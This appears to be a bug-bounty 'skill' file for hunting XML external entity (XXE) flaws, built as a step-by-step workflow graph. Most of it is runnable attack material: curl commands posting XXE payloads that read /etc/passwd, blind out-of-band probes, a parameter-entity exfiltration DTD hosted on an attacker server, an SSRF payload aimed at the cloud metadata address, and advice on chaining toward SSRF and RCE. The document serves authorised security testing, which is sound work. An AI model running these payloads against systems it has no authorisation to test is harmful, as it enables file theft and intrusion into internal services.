---
name: hunt-xxe
description: Hunting skill for xxe vulnerabilities. Built from 10 public bug bounty reports including SVG-upload XXE, Office-doc (PPTX/DOCX) XXE, SOAP XXE, SAML AssertionConsumer XXE, blind OOB XXE via DTD callback, parameter-entity XXE, XXE-to-LFI, XXE-to-SSRF, and XXE-to-RCE chains (Adobe Commerce CosmicSting CVE-2024-34102). Use when hunting XXE on any target — emphasis on OOB-Or-It-Didn't-Happen Gate for blind cases.
sources: github, hackerone_public, assetnote_research, splunk_security
report_count: 10
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "URL patterns: /api/v*/xml, /upload, /saml/acs, /soap/*, /xmlrpc"
  - "Headers: Content-Type: application/xml, text/xml, application/soap+xml"
  - "Tech stack: Java (Spring/Struts), PHP (DOMDocument), Python (lxml), Ruby (Nokogiri < 1.13)"
requires:
  - "XML endpoint reachable with Content-Type: application/xml"
skip_if:
  - "No XML endpoints found or parser hardened (no entity expansion)"
  - "Target is API-only JSON service"
related_skills:
  hunt-ssrf: "Chain XXE to SSRF for internal network access"
  hunt-file-upload: "XXE via document upload features"
  hunt-rce: "XXE to RCE chains"

## GRAPH

### 1. DETECT_XML_ENTRYPOINT
type: detect
action: "Identify XML endpoint via Content-Type and patterns"
run: |
  curl -s -I "https://$TARGET/api/v1/xml" | grep -iE 'content-type|xml'
pass: "XML endpoint detected" → 2. PROBE_INLINE_XXE
fail: "No XML endpoint" → 6. NOT_VULNERABLE
note: "Look for /api/v*/xml, /upload, /saml/acs, /soap/* patterns"

### 2. PROBE_INLINE_XXE
type: probe
action: "Test inline XXE file read"
run: |
  curl -X POST "https://$TARGET/api/v1/xml" \
    -H "Content-Type: application/xml" \
    -H "Cookie: $SESSION_COOKIE" \
    -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root><data>&xxe;</data></root>'
pass: "File content reflected in response body" → 4. EXFIL_OOB
fail: "No reflection, parser may be hardened or OOB required" → 3. BLIND_OOB
note: "Classic in-band XXE test; absence of reflection triggers blind OOB"

### 3. BLIND_OOB
type: detect
action: "Test blind OOB via external entity"
run: |
  curl -X POST "https://$TARGET/api/v1/xml" \
    -H "Content-Type: application/xml" \
    -H "Cookie: $SESSION_COOKIE" \
    -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://YOUR.BURPCOLLABORATOR.net/xxe-test">]><root><data>&xxe;</data></root>'
pass: "DNS/HTTP callback received" → 4. EXFIL_OOB
fail: "No callback, parser hardened" → 6. NOT_VULNERABLE
note: "Confirm parser makes outbound connections"

### 4. EXFIL_OOB
type: exploit
action: "Escalate to file exfiltration via OOB or error-based"
run: |
  curl -X POST "https://$TARGET/api/v1/xml" \
    -H "Content-Type: application/xml" \
    -H "Cookie: $SESSION_COOKIE" \
    -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % file SYSTEM "file:///etc/passwd"><!ENTITY % dtd SYSTEM "http://YOUR-SERVER/evil.dtd">%dtd;]><root><data>trigger</data></root>'
pass: "Sensitive data exfiltrated to attacker server" → 5. WRITE_FINDING
fail: "Exfil blocked" → 6. NOT_VULNERABLE
note: "Two-stage OOB or error-based exfil"

### 5. WRITE_FINDING
type: report
action: "Document XXE finding"
run: |
  echo "XXE found: file read /etc/passwd via $TARGET/api/v1/xml" > finding.md
  echo "Evidence: response body, OOB callback logs" >> finding.md
  echo "Impact: sensitive data exposure" >> finding.md
pass: "SKIP"
fail: "SKIP"
note: "Include payload, evidence, and impact in report"

### 6. NOT_VULNERABLE
type: report
action: "Document non-vulnerable endpoint"
run: |
  echo "Endpoint $TARGET/api/v1/xml not vulnerable to XXE" > finding.md
pass: "SKIP"
fail: "SKIP"
note: "Record and move on"

## PAYLOADS

- `<!ENTITY xxe SYSTEM "file:///etc/passwd">` (classic file read)
- `<!ENTITY xxe SYSTEM "http://YOUR.BURPCOLLABORATOR.net/xxe-test">` (blind OOB)
- `<!ENTITY ssrf SYSTEM "http://169.254.169.254/latest/meta-data/">` (SSRF)
- SVG XXE: `<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><svg><text>&xxe;</text></svg>`
- DOCX/XLSX XXE: inject into `[Content_Types].xml` with entity
- Parameter-entity OOB: `<!ENTITY % file SYSTEM "file:///etc/passwd"><!ENTITY % dtd SYSTEM "http://attacker.com/dtd">%dtd;`

## VALIDATION

1. Can the attacker read arbitrary files (e.g., /etc/passwd) or trigger an OOB callback with file contents?
2. Does the victim lose sensitive data (credentials, config, PII) as a result of the exfiltration?
3. Is the exploit reproducible in a single curl command within 10 minutes from scratch?

## CHAINS

| Finding | Chain to | Combined impact |
|---|---|---|
| XXE on API endpoint | hunt-ssrf | File read → SSRF → internal service access |
| XXE on file upload | hunt-file-upload | Upload malicious document → OOB exfil |
| XXE on SAML endpoint | hunt-sharepoint | Read config → RCE via ViewState |

## REFERENCES

- Mail.ru — Pulse RSS/Atom feed XXE (H1 #505947)
- Twitter — SOAP/SXMP servlet XXE (H1 #248668)
- Zivver — SVG profile-picture upload XXE → SSRF (H1 #897244)
- Open-Xchange — Blind XXE via PowerPoint import (H1 #334488)
- Uber — Blind OOB XXE (H1 #154096)
- Adobe Commerce — CosmicSting CVE-2024-34102 (Assetnote writeup)
- Additional: GitHub XXE research, HackerOne public reports, Assetnote research
